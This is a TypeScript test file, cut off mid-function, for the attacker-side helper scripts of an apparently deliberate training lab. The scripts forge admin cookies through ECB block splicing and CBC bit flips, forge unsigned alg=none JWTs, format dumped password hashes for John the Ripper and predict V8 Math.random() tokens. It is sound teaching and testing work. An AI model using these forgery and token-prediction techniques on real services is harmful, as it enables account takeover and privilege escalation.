import { test } from "node:test";
import assert from "node:assert/strict";
import { createCipheriv, createDecipheriv, createHash, createHmac } from "node:crypto";
import { spawnSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import zlib from "node:zlib";

// The attacker's crypto helpers (attacker/tools), run with `python3 -I` on fixtures. They hold no AES:
// the tests encrypt and decrypt with a fixture key, the tools never see it. v8-random.py needs z3
// (python3-z3 in the attacker image) and is skipped where the host has none.

const tool = (name: string) => new URL(`../../attacker/tools/${name}`, import.meta.url).pathname;
interface Run { tokens: string[]; next: string[] }
const fixture = <T>(name: string): T => JSON.parse(readFileSync(new URL(`../fixtures/a02/${name}`, import.meta.url), "utf8")) as T;

const py = (script: string, args: string[], input?: string) =>
  spawnSync("python3", ["-I", tool(script), ...args], { encoding: "utf8", input, timeout: 120_000 });

const hasPython = spawnSync("python3", ["-I", "-c", "pass"]).status === 0;
const hasZ3 = hasPython && spawnSync("python3", ["-I", "-c", "import z3"]).status === 0;

const KEY = Buffer.from("fixture-key-0123".padEnd(16, "0").slice(0, 16)); // a fixture, not a secret
const b64u = (b: Buffer) => b.toString("base64url");
const ecb = (text: string) => { const c = createCipheriv("aes-128-ecb", KEY, null); return Buffer.concat([c.update(text, "utf8"), c.final()]); };
const unEcb = (b: Buffer) => { const d = createDecipheriv("aes-128-ecb", KEY, null); d.setAutoPadding(false); return Buffer.concat([d.update(b), d.final()]).toString("latin1"); };

const prefs = fixture<{ key: string; ecb: { plain: string; value: string }; cbc: { plain: string; value: string } }>("prefs.json");
const JAR = new URL("../fixtures/a02/cookies.txt", import.meta.url).pathname;
const HEAD = "v=1&user=anna.berg&lang=sv&name=";
const openEcb = (b: Buffer) => { const d = createDecipheriv("aes-128-ecb", KEY, null); return Buffer.concat([d.update(b), d.final()]).toString("latin1"); };
/** A CBC value as the cookie holds it: the IV first, then the blocks. */
const openCbc = (value: Buffer) => { const d = createDecipheriv("aes-128-cbc", KEY, value.subarray(0, 16)); d.setAutoPadding(false); return Buffer.concat([d.update(value.subarray(16)), d.final()]); };
const pad16 = (text: string) => Buffer.concat([Buffer.from(text), Buffer.alloc(16 - text.length, 16 - text.length)]);

test("the fixture key is the test key", () => {
  assert.equal(Buffer.from(prefs.key, "hex").toString(), KEY.toString());
});

test("ecb-blocks.py split shows the repeated block, in plain words", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("ecb-blocks.py", ["split", prefs.ecb.value]);
  assert.equal(r.status, 0, r.stderr);
  const lines = r.stdout.trim().split("\n");
  const raw = Buffer.from(prefs.ecb.value, "base64url");
  const rows = lines.slice(0, raw.length / 16);
  assert.equal(rows.length, 5);
  rows.forEach((row, i) => {
    const hex = raw.subarray(i * 16, i * 16 + 16).toString("hex").slice(0, 8);
    assert.equal(row, `${i} ${hex}${i === 3 ? " = block 2" : ""}`);
  });
  assert.equal(lines[5], "Blocks 2 and 3 are identical: the same 16 bytes in give the same 16 bytes out.");
  assert.equal(lines.length, 6);
});

test("ecb-blocks.py split --full prints all 32 hex digits and reads a cookie jar by its path", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("ecb-blocks.py", ["split", JAR, "--full"]);
  assert.equal(r.status, 0, r.stderr);
  const raw = Buffer.from(prefs.ecb.value, "base64url");
  assert.equal(r.stdout.split("\n")[0], `0 ${raw.subarray(0, 16).toString("hex")}`);
  assert.match(r.stdout, /Blocks 2 and 3 are identical/);
});

test("ecb-blocks.py split says when no two blocks are the same (CBC)", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("ecb-blocks.py", ["split", prefs.cbc.value]);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stdout.trimEnd().split("\n").at(-1), "No two blocks are the same.");
  assert.doesNotMatch(r.stdout, /= block/);
});

test("ecb-blocks.py cookie prints the jar's nordvik_prefs value, HttpOnly lines included", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("ecb-blocks.py", ["cookie", JAR]);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stdout, `${prefs.ecb.value}\n`);
  assert.notEqual(py("ecb-blocks.py", ["cookie", "/nonexistent-jar.txt"]).status, 0);
});

test("ecb-blocks.py join of two ECB cookies makes an admin cookie that decrypts with valid padding", { skip: !hasPython && "python3 missing" }, () => {
  const c1 = b64u(ecb(`${HEAD}AAAAAAAAAA&role=customer`));
  const c2 = b64u(ecb(`${HEAD}admin${" ".repeat(11)}AA&role=customer`));
  assert.equal(Buffer.from(c2, "base64url").length, 80);
  const r = py("ecb-blocks.py", ["join", `${c1}:0-2`, `${c2}:2`, `${c2}:4`]);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(openEcb(Buffer.from(r.stdout.trim(), "base64url")), `${HEAD}AAAAAAAAAA&role=admin${" ".repeat(11)}`);
});

test("ecb-blocks.py flip turns a CBC cookie's last block into the wanted words, in plain words", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("ecb-blocks.py", ["flip", prefs.cbc.value, "--from", "&role=customer", "--to", "&role=admin"]);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stderr, "");
  assert.match(r.stdout, /^[A-Za-z0-9_-]+\n$/, "only the new value is printed");
  const before = openCbc(Buffer.from(prefs.cbc.value, "base64url"));
  const after = openCbc(Buffer.from(r.stdout.trim(), "base64url"));
  assert.equal(after.length, before.length);
  assert.deepEqual(after.subarray(0, 32), before.subarray(0, 32), "the blocks before are untouched");
  assert.notDeepEqual(after.subarray(32, 48), before.subarray(32, 48), "the block before the flipped one turned to noise");
  assert.deepEqual(after.subarray(48), pad16("&role=admin"), "the last block reads &role=admin with valid PKCS#7 padding");
});

test("ecb-blocks.py flip takes a cookie jar, and --block picks another block", { skip: !hasPython && "python3 missing" }, () => {
  const viaJar = py("ecb-blocks.py", ["flip", JAR, "--from", "&role=customer", "--to", "&role=admin"]);
  assert.equal(viaJar.status, 0, viaJar.stderr);
  const raw = Buffer.from(prefs.ecb.value, "base64url");
  const out = Buffer.from(viaJar.stdout.trim(), "base64url");
  assert.equal(out.length, raw.length);
  assert.deepEqual(out.subarray(0, 48), raw.subarray(0, 48));
  const block = py("ecb-blocks.py", ["flip", prefs.cbc.value, "--from", "Anna Berg-Larse", "--to", "Anna Berg-Admin", "--block", "3"]);
  assert.equal(block.status, 0, block.stderr);
  const plain = openCbc(Buffer.from(block.stdout.trim(), "base64url"));
  assert.deepEqual(plain.subarray(32, 48), Buffer.from("Anna Berg-Admin" + "n"), "plain block 2 reads as wanted (the padding byte cancels out, the 16th byte stays)");
  assert.deepEqual(plain.subarray(0, 16), openCbc(Buffer.from(prefs.cbc.value, "base64url")).subarray(0, 16));
});

test("ecb-blocks.py flip refuses text over 15 bytes, naming the limit, and the old positional form", { skip: !hasPython && "python3 missing" }, () => {
  const sixteen = py("ecb-blocks.py", ["flip", prefs.cbc.value, "--from", "&role=customer", "--to", "0123456789abcdef"]);
  assert.equal(sixteen.status, 1);
  assert.match(sixteen.stderr, /15/);
  assert.equal(sixteen.stdout, "");
  assert.notEqual(py("ecb-blocks.py", ["flip", prefs.cbc.value, "1", "0123456789abcdef", "0123456789abcdeX"]).status, 0);
  assert.notEqual(py("ecb-blocks.py", ["flip", prefs.cbc.value, "--from", "a", "--to", "b", "--block", "0"]).status, 0);
});

test("ecb-blocks.py flip on a GCM-shaped value warns and flips the 16 bytes before the last 16", { skip: !hasPython && "python3 missing" }, () => {
  const gcm = Buffer.alloc(42, 7); // 12-byte nonce, 14 bytes of ciphertext, 16-byte tag
  const r = py("ecb-blocks.py", ["flip", b64u(gcm), "--from", "&role=customer", "--to", "&role=admin"]);
  assert.equal(r.status, 0, r.stderr);
  assert.match(r.stderr, /not a whole number of 16-byte blocks/);
  const out = Buffer.from(r.stdout.trim(), "base64url");
  assert.equal(out.length, 42);
  const delta = Buffer.from(pad16("&role=customer").map((b, i) => b ^ pad16("&role=admin")[i]!));
  assert.deepEqual(out.subarray(0, 10), gcm.subarray(0, 10));
  assert.deepEqual(out.subarray(10, 26), Buffer.from(gcm.subarray(10, 26).map((b, i) => b ^ delta[i]!)));
  assert.deepEqual(out.subarray(26), gcm.subarray(26));
});

// --- jwt.py ---

const jwtFixture = fixture<{ secret: string; token: string; john: string }>("jwt.json");
const parts = (token: string) => token.split(".");
const json = (b64: string) => JSON.parse(Buffer.from(b64, "base64url").toString()) as Record<string, unknown>;

test("jwt.py decode prints the header and the claims as indented JSON and the signature's size", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("jwt.py", ["decode", jwtFixture.token]);
  assert.equal(r.status, 0, r.stderr);
  const [h, c] = parts(jwtFixture.token) as [string, string];
  assert.equal(r.stdout, `${JSON.stringify(json(h), null, 2)}\n${JSON.stringify(json(c), null, 2)}\nsignature: 32 bytes\n`);
  const none = py("jwt.py", ["decode", `${h}.${c}.`]);
  assert.equal(none.stdout.trimEnd().split("\n").at(-1), "signature: none");
  assert.notEqual(py("jwt.py", ["decode", "not-a-token"]).status, 0);
});

test("jwt.py sign makes an HS256 token that Node's HMAC verifies, with the default claims and a fresh iat and exp", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("jwt.py", ["sign", "--secret", jwtFixture.secret, "sub=erik.lund", "role=admin", "level=7"]);
  assert.equal(r.status, 0, r.stderr);
  const token = r.stdout.trim();
  const [h, c, s] = parts(token) as [string, string, string];
  assert.equal(Buffer.from(h, "base64url").toString(), '{"alg":"HS256","typ":"JWT"}');
  assert.equal(s, createHmac("sha256", jwtFixture.secret).update(`${h}.${c}`).digest("base64url"));
  const claims = json(c);
  assert.deepEqual({ sub: claims.sub, role: claims.role, level: claims.level, iss: claims.iss, aud: claims.aud }, { sub: "erik.lund", role: "admin", level: 7, iss: "nordvik-portal", aud: "nordvik-app" });
  const now = Date.now() / 1000;
  assert.ok(Math.abs((claims.iat as number) - now) < 60);
  assert.equal((claims.exp as number) - (claims.iat as number), 3600);
});

test("jwt.py sign --from keeps the decoded claims (never verifying them) and lets the arguments override", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("jwt.py", ["sign", "--secret", "other-fake-secret", "--from", jwtFixture.token, "role=admin"]);
  assert.equal(r.status, 0, r.stderr);
  const claims = json(parts(r.stdout.trim())[1]!);
  assert.equal(claims.sub, "anna.berg");
  assert.equal(claims.role, "admin");
  assert.notEqual(claims.iat, 1700000000, "iat is now");
  const given = py("jwt.py", ["sign", "--secret", "x", "--from", jwtFixture.token, "exp=1700003600"]);
  assert.equal(json(parts(given.stdout.trim())[1]!).exp, 1700003600, "an exp that is given stays");
});

test("jwt.py forge --alg None makes a token with an empty signature and the given claims", { skip: !hasPython && "python3 missing" }, () => {
  for (const alg of ["none", "None", "NONE"]) {
    const r = py("jwt.py", ["forge", "--alg", alg, "sub=erik.lund", "role=admin"]);
    assert.equal(r.status, 0, r.stderr);
    const token = r.stdout.trim();
    assert.match(token, /^[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.$/);
    const [h, c] = parts(token) as [string, string];
    assert.equal(Buffer.from(h, "base64url").toString(), `{"alg":"${alg}","typ":"JWT"}`);
    assert.deepEqual({ sub: json(c).sub, role: json(c).role }, { sub: "erik.lund", role: "admin" });
  }
  assert.notEqual(py("jwt.py", ["forge", "--alg", "HS256", "sub=x"]).status, 0, "forge makes only unsigned tokens");
});

test("jwt.py john prints the line John's HMAC-SHA256 format reads", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("jwt.py", ["john", jwtFixture.token]);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stdout, `${jwtFixture.john}\n`);
  assert.notEqual(py("jwt.py", ["john", `${parts(jwtFixture.token).slice(0, 2).join(".")}.`]).status, 0, "an unsigned token has nothing to crack");
});

test("jwt.py john refuses a token that is not HS256: there is no shared secret to crack", { skip: !hasPython && "python3 missing" }, () => {
  const [, c, sig] = parts(jwtFixture.token) as [string, string, string];
  const es = `${Buffer.from('{"alg":"ES256","typ":"JWT"}').toString("base64url")}.${c}.${sig}`;
  const r = py("jwt.py", ["john", es]);
  assert.equal(r.status, 1);
  assert.match(r.stderr, /This token is ES256: there is no shared secret to crack\./);
  assert.equal(r.stdout, "");
});

// --- john-dump.py ---

const pageOf = (kind: string) => readFileSync(new URL(`../fixtures/a02/results-${kind}.html`, import.meta.url), "utf8");
/** The rows of a results fixture as [name, description] pairs, read by a regex (the tool reads them with html.parser). */
const rowsOf = (kind: string) => [...pageOf(kind).matchAll(/<td class="cell-clip">(.*?)<\/td><td class="cell-clip muted-cell">(.*?)<\/td>/g)].map((m) => [m[1]!, m[2]!] as const);
/** Runs john-dump.py's converters on a page (the module is loaded by path: its name has a hyphen). */
function convert(kind: string, known?: string, salt?: string): { rows: string[][]; lines: string[]; format: string } {
  const code = `
import importlib.util, json, sys
spec = importlib.util.spec_from_file_location("john_dump", ${JSON.stringify(tool("john-dump.py"))})
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)
rows = mod.parse_rows(sys.stdin.read())
lines, fmt = mod.convert(rows, known=${known ? JSON.stringify(known) : "None"}, salt=${salt ? JSON.stringify(salt) : "None"})
print(json.dumps({"rows": rows, "lines": lines, "format": fmt}))
`;
  const r = spawnSync("python3", ["-I", "-c", code], { encoding: "utf8", input: pageOf(kind) });
  assert.equal(r.status, 0, r.stderr);
  return JSON.parse(r.stdout) as { rows: string[][]; lines: string[]; format: string };
}

test("john-dump.py reads the results table's name and description cells", { skip: !hasPython && "python3 missing" }, () => {
  assert.deepEqual(convert("md5").rows, rowsOf("md5").map(([n, d]) => [n, d]));
});

test("john-dump.py turns 32 hex digits into a raw-md5 line", { skip: !hasPython && "python3 missing" }, () => {
  const r = convert("md5");
  assert.deepEqual(r.lines, rowsOf("md5").map(([n, d]) => `${n}:${d}`));
  assert.equal(r.format, "raw-md5");
});

test("john-dump.py turns <salt>$<32 hex> into a dynamic_4 line", { skip: !hasPython && "python3 missing" }, () => {
  const r = convert("md5-salt");
  assert.deepEqual(r.lines, rowsOf("md5-salt").map(([n, d]) => { const [salt, hex] = d.split("$") as [string, string]; return `${n}:$dynamic_4$${hex}$${salt}`; }));
  assert.equal(r.format, "dynamic_4");
});

test("john-dump.py turns 40 hex digits into raw-sha1, dynamic_25 with --salt, dynamic_24 with --known", { skip: !hasPython && "python3 missing" }, () => {
  const rows = rowsOf("sha1");
  const plain = convert("sha1");
  assert.deepEqual(plain.lines, rows.map(([n, d]) => `${n}:${d}`));
  assert.equal(plain.format, "raw-sha1");
  const salted = convert("sha1", undefined, "nordvik");
  assert.deepEqual(salted.lines, rows.map(([n, d]) => `${n}:$dynamic_25$${d}$nordvik`));
  assert.equal(salted.format, "dynamic_25");
  const known = convert("sha1", "erik.lund:fake-two");
  assert.deepEqual(known.lines, [`erik.lund:$dynamic_24$${rows[1]![1]}$fake-two`]);
  assert.equal(known.format, "dynamic_24");
});

test("john-dump.py turns pbkdf2_sha1 rows into John's pbkdf2-hmac-sha1 lines and keeps argon2id as it is", { skip: !hasPython && "python3 missing" }, () => {
  const pb = convert("pbkdf2");
  assert.deepEqual(pb.lines, rowsOf("pbkdf2").map(([n, d]) => { const [, rounds, salt, hex] = d.split("$") as [string, string, string, string]; return `${n}:$pbkdf2-hmac-sha1$${rounds}.${Buffer.from(salt).toString("hex")}.${hex}`; }));
  assert.equal(pb.format, "pbkdf2-hmac-sha1");
  const ar = convert("argon2");
  assert.deepEqual(ar.lines, rowsOf("argon2").map(([n, d]) => `${n}:${d}`));
  assert.equal(ar.format, "argon2");
});

test("john-dump.py refuses a bad scope before any request", { skip: !hasPython && "python3 missing" }, () => {
  const r = py("john-dump.py", ["not a scope"]);
  assert.equal(r.status, 1);
  assert.notEqual(r.stderr, "");
  assert.equal(py("john-dump.py", ["--help"]).status, 0);
});

// --- club-sign.py ---

test("club-sign.py --dry-run prints the body and the HMAC-SHA256 of it, and sends nothing", { skip: !hasPython && "python3 missing" }, () => {
  const key = "DEMO-CLUB-SIGNING-KEY-NOT-REAL"; // secret-scan:allow
  for (const args of [["--key", key], ["--key", "-"]]) {
    const r = py("club-sign.py", [...args, "--dry-run", "http://192.0.2.1:9/v/key-in-bundle/vulnerable/", "erik.lund", "500"], args[1] === "-" ? `${key}\n` : undefined);
    assert.equal(r.status, 0, r.stderr);
    const lines = r.stdout.trim().split("\n");
    assert.equal(lines.length, 2);
    const body = lines[0]!.replace(/^body: /, "");
    assert.equal(body, '{"member":"erik.lund","points":500,"reason":"goodwill"}');
    assert.equal(lines[1], `signature: ${createHmac("sha256", key).update(body).digest("hex")}`);
  }
  const reason = py("club-sign.py", ["--key", "k", "--reason", "winter bonus", "--dry-run", "http://192.0.2.1:9/", "mats.sol", "5"]);
  assert.match(reason.stdout, /"reason":"winter bonus"/);
  assert.notEqual(py("club-sign.py", ["--key", "k", "--dry-run", "http://192.0.2.1:9/", "mats.sol", "many"]).status, 0);
});

// --- use-cookie.py and hash-speed.py (the parts that need no network or John) ---

test("use-cookie.py refuses an empty value before any request, and its cookie names are the collector's", { skip: !hasPython && "python3 missing" }, () => {
  const empty = py("use-cookie.py", ["ecb-prefs-cookie/vulnerable", ""]);
  assert.equal(empty.status, 1);
  assert.equal(empty.stderr.trim(), "Nothing to stash: the value is empty.");
  const fromStdin = py("use-cookie.py", ["ecb-prefs-cookie/vulnerable"], "\n");
  assert.equal(fromStdin.status, 1);
  assert.match(fromStdin.stderr, /Nothing to stash/);
  assert.notEqual(py("use-cookie.py", ["no-such-variant/vulnerable", "x"]).status, 0);
  assert.notEqual(py("use-cookie.py", ["ecb-prefs-cookie/odd", "x"]).status, 0);
  const read = (file: string, pattern: RegExp) => [...readFileSync(file, "utf8").matchAll(pattern)].map((m) => [m[1]!, m[2]!.replace(/[" ]/g, "")] as const);
  const collectorFile = new URL("../../attacker/collector.py", import.meta.url).pathname;
  const collector = read(collectorFile, /^ {4}"([a-z0-9-]+)": \(\(([^)]*)\), "[a-z/]+"\),$/gm);
  const helper = read(tool("use-cookie.py"), /^ {4}"([a-z0-9-]+)": \(([^)]*)\),$/gm);
  assert.equal(collector.length, 11);
  // A08 unsigned-cookie: the shop's role cookie, landing on the back office.
  assert.equal(Object.fromEntries(collector)["unsigned-cookie"], "nordvik_profile,");
  assert.match(readFileSync(collectorFile, "utf8"), /^ {4}"unsigned-cookie": \(\("nordvik_profile",\), "admin"\),$/m);
  assert.match(readFileSync(collectorFile, "utf8"), /^USE_COOKIE_SHOP = \([^)]*"unsigned-cookie"[^)]*\)$/m);
  assert.deepEqual(helper, collector, "the helper's lessons and cookie names are the collector's");
  assert.equal(Object.fromEntries(collector)["session-logout"], "nordvik_portal_session,nordvik_portal_remember");
  // random-share-link stashes a share token, not a cookie: no name on either side, and its landing is the link.
  assert.match(readFileSync(collectorFile, "utf8"), /^ {4}"random-share-link": \(\(\), "share\/"\),$/m);
  assert.match(readFileSync(tool("use-cookie.py"), "utf8"), /^ {4}"random-share-link": \(\),$/m);
});

test("use-cookie.py needs the name= prefix where a lesson sets two cookies, before any request", { skip: !hasPython && "python3 missing" }, () => {
  for (const value of ["abc", "nordvik_prefs=abc"]) {
    const r = py("use-cookie.py", ["session-logout/vulnerable", value]);
    assert.equal(r.status, 1, value);
    assert.match(r.stderr, /nordvik_portal_session= or nordvik_portal_remember=/);
  }
  assert.match(py("use-cookie.py", ["session-logout/vulnerable", ""]).stderr, /Nothing to stash/);
});

test("use-cookie.py takes a share token for random-share-link and refuses one that is not base64url", { skip: !hasPython && "python3 missing" }, () => {
  const bad = py("use-cookie.py", ["random-share-link/naive", "../admin"]);
  assert.equal(bad.status, 1);
  assert.match(bad.stderr, /not a share token/);
  assert.equal(py("use-cookie.py", ["random-share-link/naive", ""]).stderr.trim(), "Nothing to stash: the value is empty.");
});

test("use-cookie.py reads a value that starts with - as the value, never as an option (with or without --)", { skip: !hasPython && "python3 missing" }, () => {
  // Random tokens and base64url values can start with "-": each reaches the value's own checks, before any request.
  for (const args of [["random-share-link/naive", "-Ab!"], ["random-share-link/naive", "--", "-Ab!"], ["random-share-link/naive", "--x!"]]) {
    const r = py("use-cookie.py", args);
    assert.equal(r.status, 1, args.join(" "));
    assert.match(r.stderr, new RegExp(`'${args.at(-1)}' is not a share token`), args.join(" "));
  }
  for (const value of ["-x", "-h", "--help"]) {
    const r = py("use-cookie.py", ["session-logout/vulnerable", value]);
    assert.equal(r.status, 1, value);
    assert.match(r.stderr, /sets two cookies/, value);
  }
  assert.notEqual(py("use-cookie.py", ["ecb-prefs-cookie/vulnerable", "a", "b"]).status, 0, "one value only");
  assert.equal(py("use-cookie.py", ["--help"]).status, 0, "--help as the only argument still helps");
});

test("hash-speed.py checks its arguments", { skip: !hasPython && "python3 missing" }, () => {
  assert.equal(py("hash-speed.py", ["--help"]).status, 0);
  assert.equal(py("hash-speed.py", ["--threads", "0"]).status, 1);
});


test("ecb-blocks.py join cuts and pastes blocks into a new value (ECB cut and paste)", { skip: !hasPython && "python3 missing" }, () => {
  const a = ecb("name=erik;role=1;xxxxxxxxxxxxxxxxxxxx"); // block 0 is "name=erik;role=1"
  const b = ecb("0123456789abcdef" + "a".repeat(32));
  const r = py("ecb-blocks.py", ["join", `${b64u(a)}:0-0`, `${b64u(b)}:1-2`, `${b64u(a)}:1`]);
  assert.equal(r.status, 0, r.stderr);
  const out = Buffer.from(r.stdout.trim(), "base64url");
  assert.equal(out.length, 64);
  assert.deepEqual(out, Buffer.concat([a.subarray(0, 16), b.subarray(16, 48), a.subarray(16, 32)]));
  assert.equal(unEcb(out.subarray(0, 16)), "name=erik;role=1");
  assert.equal(unEcb(out.subarray(16, 48)), "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa");
});

test("ecb-blocks.py split then join of every block gives the value back", { skip: !hasPython && "python3 missing" }, () => {
  const v = b64u(ecb("x".repeat(70)));
  const n = Buffer.from(v, "base64url").length / 16;
  const r = py("ecb-blocks.py", ["join", `${v}:0-${n - 1}`]);
  assert.equal(r.stdout.trim(), v);
});

test("v8-random.py says `no state found` for tokens that are not Math.random() hex, before it needs z3", { skip: !hasPython && "python3 missing" }, () => {
  // Fixed's base64url links (random-share-link): no state to find, and no traceback.
  const r = py("v8-random.py", ["Zq0f9wTt3y2_1mKbVv8XcA", "9fJ-0aQd2Lw4pXs7Ue1Ryg", "b3Nn6TzQe0Wm5Hc-8Yk2Pw", "x7Lp2Ds9Fa1Gk4Jq-0Mn3w", "Qw8Er5Ty1Ui3Op6As9Df0g"]);
  assert.equal(r.status, 1, r.stderr);
  assert.equal(r.stdout.trim(), "no state found");
  assert.doesNotMatch(r.stderr, /Traceback/);
  assert.equal(py("v8-random.py", ["ABCDEF0123", "1", "2", "3", "4"]).stdout.trim(), "no state found", "upper case is not toString(16)");
  assert.equal(py("v8-random.py", ["123456789abcdef", "1", "2", "3", "4"]).stdout.trim(), "no state found", "15 digits are more than 53 bits");
});

test("v8-random.py finds no state in Naive's four-digit tokens", { skip: !hasZ3 && "python3 or z3 missing" }, () => {
  const r = py("v8-random.py", ["3f9a", "c021", "07be", "e4d5", "91a0"]);
  assert.equal(r.stdout.trim(), "no state found");
  assert.equal(r.status, 1);
});

for (const name of ["short", "long"]) {
  test(`v8-random.py predicts the next five Math.random() tokens of a Node 24 recording (${name})`, { skip: !hasZ3 && "python3 or z3 missing" }, () => {
    const f = fixture<Record<string, Run>>("v8-random.json")[name]!;
    const r = py("v8-random.py", f.tokens);
    assert.equal(r.status, 0, r.stderr);
    assert.deepEqual(r.stdout.trim().split("\n"), f.next);
  });
}

test("v8-random.py says `no state found` for values that are not V8 output, and wants 5 tokens", { skip: !hasZ3 && "python3 or z3 missing" }, () => {
  const r = py("v8-random.py", ["1234567890abc", "0fedcba987654", "2468ace13579b", "13579bdf2468a", "0000000000001"]);
  assert.equal(r.stdout.trim(), "no state found");
  assert.notEqual(r.status, 0);
  assert.notEqual(py("v8-random.py", ["1", "2", "3"]).status, 0);
  assert.notEqual(py("v8-random.py", ["xyz", "2", "3", "4", "5"]).status, 0);
});

test("mt-clone.py is gone (random-share-link's Naive is a short token, not a Mersenne Twister)", () => {
  assert.throws(() => readFileSync(tool("mt-clone.py")), /ENOENT/);
  assert.throws(() => readFileSync(new URL("../fixtures/a02/mt19937.json", import.meta.url)), /ENOENT/);
});

test("ecb-blocks.py refuses what is not whole blocks, bad ranges and block 0 for flip", { skip: !hasPython && "python3 missing" }, () => {
  const v = b64u(ecb("0123456789abcdef0123456789abcdef"));
  assert.notEqual(py("ecb-blocks.py", ["split", b64u(Buffer.from("short"))]).status, 0);
  assert.notEqual(py("ecb-blocks.py", ["split", "not base64!"]).status, 0);
  assert.notEqual(py("ecb-blocks.py", ["join", `${v}:0-9`]).status, 0);
  assert.notEqual(py("ecb-blocks.py", ["join", `${v}:2-1`]).status, 0);
  assert.notEqual(py("ecb-blocks.py", ["flip", v, "--from", "a", "--to", "b", "--block", "0"]).status, 0);
});

test("jwt.py refuses a signature that is not base64url, without a traceback", { skip: !hasPython && "python3 missing" }, () => {
  const [h, c] = jwtFixture.token.split(".") as [string, string];
  const r = py("jwt.py", ["decode", `${h}.${c}.!!!`]);
  assert.equal(r.status, 1);
  assert.doesNotMatch(r.stderr, /Traceback/);
});

test("john-dump.py and club-sign.py refuse a bad --salt and bad points", { skip: !hasPython && "python3 missing" }, () => {
  const salt = py("john-dump.py", ["sha1-static-salt/vulnerable", "--salt", "a$b"]);
  assert.equal(salt.status, 1);
  assert.match(salt.stderr, /--salt/);
  for (const points of ["1234567890", "-1", "\u0663"]) assert.equal(py("club-sign.py", ["--key", "k", "--dry-run", "http://192.0.2.1:9/", "m", points]).status, 1, points);
});

test("the collector's stash expires after ten minutes", { skip: !hasPython && "python3 missing" }, () => {
  const code = `
import sys, time
src = open(${JSON.stringify(tool("../collector.py"))}).read().replace('PAGES_DIR = "/opt/pages"', 'PAGES_DIR = ${JSON.stringify(new URL("../../attacker/pages", import.meta.url).pathname)}')
ns = {"__name__": "collector_under_test"}
exec(compile(src, "collector.py", "exec"), ns)
now = time.monotonic()
ns["STASH"][("ecb-prefs-cookie", "vulnerable", "nordvik_prefs")] = ("abc", now - 599)
ns["STASH"][("ecb-prefs-cookie", "naive", "nordvik_prefs")] = ("abc", now - 601)
ns["STASH"][("session-logout", "naive", "nordvik_portal_session")] = ("old", now - 601)
ns["STASH"][("session-logout", "naive", "nordvik_portal_remember")] = ("new", now - 5)
print(ns["stashed"]("ecb-prefs-cookie", "vulnerable"), ns["stashed"]("ecb-prefs-cookie", "naive"), ("ecb-prefs-cookie", "naive", "nordvik_prefs") in ns["STASH"], ns["stashed"]("jwt-alg-none", "vulnerable"), ns["stashed"]("session-logout", "naive"))
`;
  const r = spawnSync("python3", ["-I", "-c", code], { encoding: "utf8", env: { COLLECTOR_BIND: "127.0.0.1" } });
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stdout.trim(), "[('nordvik_prefs', 'abc')] [] False [] [('nordvik_portal_remember', 'new')]", "each cookie of a lesson expires on its own");
});

test("the helpers carry no AES: nothing imports a cipher", () => {
  for (const name of ["ecb-blocks.py", "v8-random.py", "john-dump.py", "hash-speed.py", "use-cookie.py"]) {
    const src = readFileSync(tool(name), "utf8");
    assert.ok(!/\b(Crypto|cryptography|hashlib|hmac|ssl)\b.*import|^import (Crypto|cryptography)/m.test(src), `${name} imports no crypto library`);
  }
});


// portal-login.py and jar-cookie.py: the sign-in helpers. The sign-in itself is a stack test (attacker.test.ts);
// here only what needs no portal: the refusals before any request, and reading a jar.
test("jar-cookie.py prints the HttpOnly session cookie, a named one, and exits 1 when absent", { skip: !hasPython && "python3 missing" }, () => {
  const named = py("jar-cookie.py", [JAR, "nordvik_portal_session"]);
  assert.equal(named.status, 0, named.stderr);
  assert.equal(named.stdout, "nordvik_portal_session=fixture-session-id\n");
  const plain = py("jar-cookie.py", [JAR, "other"]);
  assert.equal(plain.stdout, "other=x\n");
  const absent = py("jar-cookie.py", [JAR, "nordvik_missing"]);
  assert.equal(absent.status, 1);
  assert.equal(absent.stdout, "");
  assert.equal(py("jar-cookie.py", ["/nonexistent-jar.txt"]).status, 1);
  assert.notEqual(py("jar-cookie.py", [JAR, "bad name;"]).status, 0, "a cookie name is a token");
});

// The per-mode jar (~/<mode>.jar) is shared by every lesson's sign-in: like curl's, it keys a cookie by (domain, path,
// name), so a second lesson's sign-in keeps the first one's session, and a request sends only the cookies whose path
// is a prefix of its path. portal-login.py is imported (main() runs only as a script) in a python3 -I child.
const LOGIN = tool("portal-login.py");
function loginJar(steps: string): unknown {
  const script = `
import importlib.util, json, os, sys, tempfile
spec = importlib.util.spec_from_file_location("portal_login", ${JSON.stringify(LOGIN)})
pl = importlib.util.module_from_spec(spec); spec.loader.exec_module(pl)
jar = os.path.join(tempfile.mkdtemp(), "naive.jar")
${steps}
`;
  const r = spawnSync("python3", ["-I", "-c", script], { encoding: "utf8" });
  assert.equal(r.status, 0, r.stderr);
  return JSON.parse(r.stdout.trim().split("\n").at(-1)!);
}

test("portal-login.py's jar keeps two lessons' sessions and sends each request only its own lesson's", { skip: !hasPython && "python3 missing" }, () => {
  const out = loginJar(`
c = pl.read_jar(jar)
pl.apply_set_cookie(c, ["nordvik_portal_session=sess-a; Path=/v/idor-invoice-id/naive/; HttpOnly; SameSite=Lax"])
pl.write_jar(jar, c)
c = pl.read_jar(jar)
pl.apply_set_cookie(c, ["nordvik_portal_session=sess-b; Path=/v/mass-assignment/naive/; HttpOnly; SameSite=Lax"])
pl.write_jar(jar, c)
c = pl.read_jar(jar)
print(json.dumps({
  "count": len(c),
  "a": pl.cookie_header(c, "/v/idor-invoice-id/naive/login"),
  "b": pl.cookie_header(c, "/v/mass-assignment/naive/invoices"),
